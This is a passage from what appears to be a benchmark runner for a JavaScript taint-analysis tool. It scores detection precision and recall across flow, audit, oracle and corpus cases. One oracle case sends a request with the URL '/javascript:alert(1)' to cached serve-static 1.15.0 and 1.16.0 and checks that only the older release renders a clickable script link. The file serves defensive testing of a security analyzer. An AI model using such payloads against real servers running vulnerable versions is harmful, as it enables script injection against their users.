          if (fs.existsSync(pkgDir + '.js')) return pkgDir + '.js';
          if (fs.existsSync(path.join(pkgDir, 'index.js'))) return path.join(pkgDir, 'index.js');
          throw new Error('cannot resolve pkg ' + id);
        };
        const ctx = vm.createContext({ Buffer, console, process, setTimeout, clearTimeout, URL, Uint8Array });
        const loadMod = (filePath) => {
          if (cache[filePath]) return cache[filePath].exports;
          if (filePath.endsWith('.json')) {
            const v = JSON.parse(fs.readFileSync(filePath, 'utf8'));
            cache[filePath] = { exports: v };
            return v;
          }
          const m = { exports: {} };
          cache[filePath] = m;
          const dir = path.dirname(filePath);
          const localReq = (id) => builtins[id] || loadMod(resolveFile(dir, id));
          const wrapped = '(function(exports, require, module, __filename, __dirname){\n' + fs.readFileSync(filePath, 'utf8') + '\n})';
          const fn = vm.runInContext(wrapped, ctx, { filename: filePath, timeout: 2000 });
          fn(m.exports, localReq, m, filePath, dir);
          return m.exports;
        };
        const serveStatic = loadMod(path.join(cacheDir, rel));
        const serve = serveStatic('/srv/public');
        const req = { method: 'GET', url: '/javascript:alert(1)', originalUrl: 'javascript:alert(1)', headers: {} };
        const res = {
          headers: {},
          setHeader(k, v) { this.headers[k] = v; },
          getHeader(k) { return this.headers[k]; },
          end(b) { bodies.push(String(b)); },
        };
        serve(req, res, () => {});
        return bodies[0] || '';
      };
      const htmlVuln = runServeStatic('cve-ab/serve-static-1.15.0.js');
      const htmlPatch = runServeStatic('cve-ab/serve-static-1.16.0.js');
      if (!htmlVuln.includes('<a href="javascript:alert(1)/">')) {
        return 'serve-static 1.15.0 did not render clickable <a href="javascript:..."> redirect in V8: ' + JSON.stringify(htmlVuln);
      }
      if (htmlPatch.includes('<a href=')) {
        return 'serve-static 1.16.0 still rendered <a href=...> redirect in V8: ' + JSON.stringify(htmlPatch);
      }
      return null;
    },
  },
];

// ---------------------------------------------------------------------------
// Runner
// ---------------------------------------------------------------------------

function fmtPct(n) {
  return (n * 100).toFixed(1) + '%';
}

async function main() {
  const argv = process.argv.slice(2);
  const args = new Set(argv);
  const wantJson = args.has('--json');
  const verbose = args.has('--verbose');
  const wantCorpus = args.has('--corpus');
  const wantOracle = args.has('--oracle') || wantCorpus;
  const corpusFilterArg = argv.find(a => a.startsWith('--corpus-filter='));
  const corpusFilter = corpusFilterArg ? corpusFilterArg.slice('--corpus-filter='.length).split(',').filter(Boolean) : null;

  const tStart = Date.now();
  let tp = 0, fp = 0, fn = 0, tn = 0, partialCount = 0, verifyFailures = 0;
  let peakRssBytes = process.memoryUsage().rss;
  const flowResults = [];
  const byCategory = Object.create(null);

  for (const c of FLOW_CASES) {
    const t0 = Date.now();
    const trace = await api.analyze(c.code, c.options || {});
    const ms = Date.now() - t0;
    const rss = process.memoryUsage().rss;
    if (rss > peakRssBytes) peakRssBytes = rss;
    const detected = trace.taintFlows.length > 0;
    const outcome = c.expectedVuln
      ? (detected ? 'TP' : 'FN')
      : (detected ? 'FP' : 'TN');
    if (outcome === 'TP') tp++;
    else if (outcome === 'FP') fp++;
    else if (outcome === 'FN') fn++;
    else tn++;
    if (trace.partial) partialCount++;

    let verifyError = null;
    if (outcome === 'TP' && c.expectedSink &&
        !hasFlowSink(trace, c.expectedSink.kind, c.expectedSink.prop)) {
      verifyError = 'expected sink ' + c.expectedSink.kind + ':' + c.expectedSink.prop +
        ' not found in emitted flows';
    }
    if (!verifyError && typeof c.verify === 'function') {
      verifyError = c.verify(trace) || null;
    }
    if (verifyError) verifyFailures++;

    if (!byCategory[c.category]) {
      byCategory[c.category] = { tp: 0, fp: 0, fn: 0, tn: 0, ms: 0 };
    }
    byCategory[c.category][outcome.toLowerCase()]++;
    byCategory[c.category].ms += ms;

    const entry = {
      id: c.id,
      category: c.category,
      expectedVuln: c.expectedVuln,
      detected,
      flows: trace.taintFlows.length,
      partial: !!trace.partial,
      outcome,
      verifyOk: !verifyError,
      verifyError,
      ms,
    };
    flowResults.push(entry);
    if (!wantJson && (verbose || outcome === 'FP' || outcome === 'FN' || trace.partial || verifyError)) {
      console.log(
        outcome.padEnd(4) + c.id.padEnd(40) +
        ('flows=' + trace.taintFlows.length).padEnd(10) +
        (trace.partial ? 'PARTIAL ' : '        ') +
        ms + ' ms' +
        (verifyError ? ' — VERIFY: ' + verifyError : '')
      );
    }
  }

  const auditResults = [];
  let auditFailures = 0;
  for (const c of AUDIT_CASES) {
    const t0 = Date.now();
    const trace = await api.analyze(c.code, { z3: false });
    const ms = Date.now() - t0;
    const err = c.check(trace);
    if (err) auditFailures++;
    auditResults.push({ id: c.id, ok: !err, error: err, ms });
    if (!wantJson && (verbose || err)) {
      console.log((err ? 'FAIL' : 'OK  ') + ' ' + c.id.padEnd(40) + ms + ' ms' + (err ? ' — ' + err : ''));
    }
  }

  const consumerResults = [];
  let consumerFailures = 0;
  for (const c of CONSUMER_CASES) {
    const t0 = Date.now();
    const err = await c.run();
    const ms = Date.now() - t0;
    if (err) consumerFailures++;
    consumerResults.push({ id: c.id, ok: !err, error: err, ms });
    if (!wantJson && (verbose || err)) {
      console.log((err ? 'FAIL' : 'OK  ') + ' ' + c.id.padEnd(40) + ms + ' ms' + (err ? ' — ' + err : ''));
    }
  }

  const oracleResults = [];
  let oracleFailures = 0;
  let oracleSkipped = 0;
  for (const c of CORE_ORACLE_PAIRS) {
    const t0 = Date.now();
    const err = c.run();
    const ms = Date.now() - t0;
    if (err) oracleFailures++;
    oracleResults.push({ id: c.id, scope: 'core', ok: !err, error: err, ms });
    if (!wantJson && (verbose || err)) {
      console.log((err ? 'FAIL' : 'OK  ') + ' ' + c.id.padEnd(40) + ms + ' ms' + (err ? ' — ' + err : ''));
    }
  }
  const cacheDir = path.join(__dirname, '..', '.corpus');
  if (wantOracle) {
    for (const c of CORPUS_ORACLE_PAIRS) {
      const missing = c.bundles.some(b => !fs.existsSync(path.join(cacheDir, b)));
      if (missing) {
        oracleSkipped++;
        oracleResults.push({ id: c.id, scope: 'corpus', skipped: true, reason: 'bundle not cached' });
        if (!wantJson && verbose) console.log('SKIP ' + c.id + ' (not cached in jsanalyze/.corpus/)');
        continue;
      }
      const t0 = Date.now();
      const err = c.run(cacheDir);
      const ms = Date.now() - t0;
      if (err) oracleFailures++;
      oracleResults.push({ id: c.id, scope: 'corpus', ok: !err, error: err, ms });
      if (!wantJson && (verbose || err)) {
        console.log((err ? 'FAIL' : 'OK  ') + ' ' + c.id.padEnd(40) + ms + ' ms' + (err ? ' — ' + err : ''));
      }
    }
  }

  const corpusResults = [];
  let corpusFailures = 0;
  const corpusCounts = { vuln: 0, safe: 0, soundWarning: 0, skipped: 0 };
  if (wantCorpus) {
    for (const c of CORPUS_CASES) {
      if (Object.prototype.hasOwnProperty.call(c, 'preScript')) {
        throw new Error('preScript stubs are forbidden in CORPUS_CASES: ' + c.id);
      }
      if (corpusFilter && !corpusFilter.some(f => c.id.includes(f))) continue;
      const classification = c.classification || (c.expectedMinFlows != null ? 'vuln' : 'safe');
      const bundleList = Array.isArray(c.bundles) ? c.bundles : (c.bundle ? [c.bundle] : []);
      const depEntries = c.deps ? Object.entries(c.deps) : [];
      const depFileEntries = c.depFiles ? Object.entries(c.depFiles) : [];
      const depDirEntries = c.depDirs ? Object.entries(c.depDirs) : [];
      const pkgFileEntries = c.pkgFiles ? Object.entries(c.pkgFiles) : [];
      let missing = false;
      for (const b of bundleList) {
        if (!fs.existsSync(path.join(cacheDir, b))) {
          missing = true;
          break;
        }
      }
      if (!missing) {
        for (const [, depPath] of depEntries) {
          if (!fs.existsSync(path.join(cacheDir, depPath))) {
            missing = true;
            break;
          }
        }
      }
      if (!missing) {
        for (const [, depPath] of depFileEntries) {
          if (!fs.existsSync(path.join(cacheDir, depPath))) {
            missing = true;
            break;
          }
        }
      }
      if (!missing) {
        for (const [, depDir] of depDirEntries) {
          if (!fs.existsSync(path.join(cacheDir, depDir))) {
            missing = true;
            break;
          }
        }
      }
      if (!missing) {
        for (const [, relCachePath] of pkgFileEntries) {
          if (!fs.existsSync(path.join(cacheDir, relCachePath))) {
            missing = true;
            break;
          }
        }
      }
      if (missing) {
        corpusCounts.skipped++;
        corpusResults.push({ id: c.id, classification, skipped: true, reason: 'bundle not cached' });
        if (!wantJson) console.log('SKIP ' + c.id + ' (not cached in jsanalyze/.corpus/)');
        continue;
      }
      const scriptNames = [];
      const files = Object.create(null);
      if (c.mode === 'node-cjs') {
        files['app.js'] = c.appJs;
      }
      for (const b of bundleList) {
        const base = path.basename(b);
        scriptNames.push(base);
        const mountPath = (c.mode === 'node-cjs' && c.pkgName && bundleList.length === 1)
          ? ('node_modules/' + c.pkgName + '/index.js')
          : base;
        files[mountPath] = fs.readFileSync(path.join(cacheDir, b), 'utf8');
      }
      if (c.mode === 'node-cjs' && c.pkgName) {
        if (c.pkgJson) {
          files['node_modules/' + c.pkgName + '/package.json'] = JSON.stringify(c.pkgJson);
        }
        for (const [relPath, relCachePath] of pkgFileEntries) {
          files['node_modules/' + c.pkgName + '/' + relPath] = fs.readFileSync(path.join(cacheDir, relCachePath), 'utf8');
        }
      }
      for (const [depPkg, depPath] of depEntries) {
        files['node_modules/' + depPkg + '/index.js'] = fs.readFileSync(path.join(cacheDir, depPath), 'utf8');
      }
      for (const [mountPath, depPath] of depFileEntries) {
        files[mountPath] = fs.readFileSync(path.join(cacheDir, depPath), 'utf8');
      }
      for (const [mountPrefix, depDir] of depDirEntries) {
        const stack = [[path.join(cacheDir, depDir), mountPrefix]];
        while (stack.length > 0) {
          const [diskDir, virtPrefix] = stack.pop();
          for (const entry of fs.readdirSync(diskDir, { withFileTypes: true })) {
            if (entry.name.startsWith('.')) continue;
            const full = path.join(diskDir, entry.name);
            const vpath = virtPrefix + '/' + entry.name;
            if (entry.isDirectory()) stack.push([full, vpath]);
            else if (entry.name.endsWith('.js') || entry.name.endsWith('.json')) {
              files[vpath] = fs.readFileSync(full, 'utf8');
            }
          }
        }
      }
      if (c.extraFiles) {
        for (const [mountPath, content] of Object.entries(c.extraFiles)) {
          files[mountPath] = content;
        }
      }
      let analyzeOpts;
      if (c.mode === 'node-cjs') {
        analyzeOpts = Object.assign({ platform: 'node' }, c.options || {}, { budget: c.budget });
      } else {
        files['index.html'] = buildCorpusHtml(c.bodyHtml, scriptNames, c.appJs);
        analyzeOpts = Object.assign({}, c.options || {}, { budget: c.budget });
      }
      const t0 = Date.now();
      const trace = await api.analyze(files, analyzeOpts);
      const ms = Date.now() - t0;
      const rss = process.memoryUsage().rss;
      if (rss > peakRssBytes) peakRssBytes = rss;
      let err = null;
      if (c.expectedMinFlows != null && trace.taintFlows.length < c.expectedMinFlows) {
        err = 'expected >= ' + c.expectedMinFlows + ' flows, got ' + trace.taintFlows.length;
      }
      if (c.expectedMaxFlows != null && trace.taintFlows.length > c.expectedMaxFlows) {
        err = 'expected <= ' + c.expectedMaxFlows + ' flows, got ' + trace.taintFlows.length;
      }
      if (!c.allowPartial && trace.partial) {
        err = (err ? err + '; ' : '') + 'unexpected partial=true';
      }
      if (!err && typeof c.verify === 'function') {
        const vErr = c.verify(trace);
        if (vErr) err = vErr;
      }
      if (err) corpusFailures++;
      if (classification === 'vuln') corpusCounts.vuln++;
      else if (classification === 'sound-warning') corpusCounts.soundWarning++;
      else corpusCounts.safe++;
      corpusResults.push({
        id: c.id,
        classification,
        ok: !err,
        error: err,
        flows: trace.taintFlows.length,
        partial: !!trace.partial,
        ms,
      });
      if (!wantJson) {
        console.log(
          (err ? 'FAIL' : 'OK  ') + ' ' + c.id.padEnd(40) +
          ('[' + classification + ']').padEnd(16) +
          ('flows=' + trace.taintFlows.length).padEnd(10) +
          (trace.partial ? 'PARTIAL ' : 'FULL    ') +
          ms + ' ms' + (err ? ' — ' + err : '')
        );
      }
    }
  }

  const totalMs = Date.now() - tStart;
  const precision = (tp + fp) > 0 ? tp / (tp + fp) : 1;
  const recall = (tp + fn) > 0 ? tp / (tp + fn) : 1;
  const f1 = (precision + recall) > 0 ? (2 * precision * recall) / (precision + recall) : 0;
  const peakRssMb = Math.round(peakRssBytes / (1024 * 1024));
  const oracleRan = oracleResults.length - oracleSkipped;
  const corpusRan = corpusResults.length - corpusCounts.skipped;

  const summary = {
    totalCases: FLOW_CASES.length,
    tp, fp, fn, tn,
    precision,
    recall,
    f1,
    partialCount,
    verifyPassed: FLOW_CASES.length - verifyFailures,
    verifyTotal: FLOW_CASES.length,
    oraclePassed: oracleRan - oracleFailures,
    oracleTotal: oracleRan,
    oracleSkipped,
    auditPassed: AUDIT_CASES.length - auditFailures,
    auditTotal: AUDIT_CASES.length,
    consumerPassed: CONSUMER_CASES.length - consumerFailures,
    consumerTotal: CONSUMER_CASES.length,
    corpusPassed: corpusRan - corpusFailures,
    corpusTotal: corpusRan,
    corpusCounts,
    totalMs,
    peakRssMb,
    byCategory,
  };

  if (wantJson) {
    console.log(JSON.stringify({ summary, flowResults, auditResults, consumerResults, oracleResults, corpusResults }, null, 2));
  } else {
    console.log('\nPrecision/Recall Benchmark Summary');
    console.log('----------------------------------');
    console.log(
      'Flows:     TP=' + tp + '  FP=' + fp + '  FN=' + fn + '  TN=' + tn +
      '  (Precision=' + fmtPct(precision) + ', Recall=' + fmtPct(recall) + ', F1=' + fmtPct(f1) + ')'
    );
    console.log('Verify:    ' + summary.verifyPassed + '/' + summary.verifyTotal + ' core reachability & expected-sink checks passed');
    console.log('Partial:   ' + partialCount + '/' + FLOW_CASES.length);
    console.log('Oracle:    ' + summary.oraclePassed + '/' + summary.oracleTotal + ' V8 differential ground-truth pairs verified' +
      (oracleSkipped > 0 ? ' (' + oracleSkipped + ' skipped)' : ''));
    console.log('Audit:     ' + summary.auditPassed + '/' + summary.auditTotal + ' opaque-call linkage checks passed');
    console.log('Consumers: ' + summary.consumerPassed + '/' + summary.consumerTotal + ' security contract checks passed');
    if (wantCorpus) {
      console.log(
        'Corpus:    ' + summary.corpusPassed + '/' + summary.corpusTotal + ' passed' +
        ' (' + corpusCounts.vuln + ' vuln, ' + corpusCounts.safe + ' safe/patched, ' +
        corpusCounts.soundWarning + ' sound-warning' +
        (corpusCounts.skipped > 0 ? ', ' + corpusCounts.skipped + ' skipped' : '') + ')'
      );
    }
    console.log('Runtime:   ' + totalMs + ' ms  |  Peak RSS: ' + peakRssMb + ' MB');
    console.log('By category:');
    for (const cat of Object.keys(byCategory)) {
      const s = byCategory[cat];
      console.log(
        '  ' + cat.padEnd(18) +
        'TP=' + String(s.tp).padEnd(4) +
        'FP=' + String(s.fp).padEnd(4) +
        'FN=' + String(s.fn).padEnd(4) +
        'TN=' + String(s.tn).padEnd(4) +
        s.ms + ' ms'
      );
    }
  }

  const ok = fp === 0 && fn === 0 && partialCount === 0 && verifyFailures === 0 &&
    oracleFailures === 0 && auditFailures === 0 && consumerFailures === 0 && corpusFailures === 0;
  process.exit(ok ? 0 : 1);
}

main();
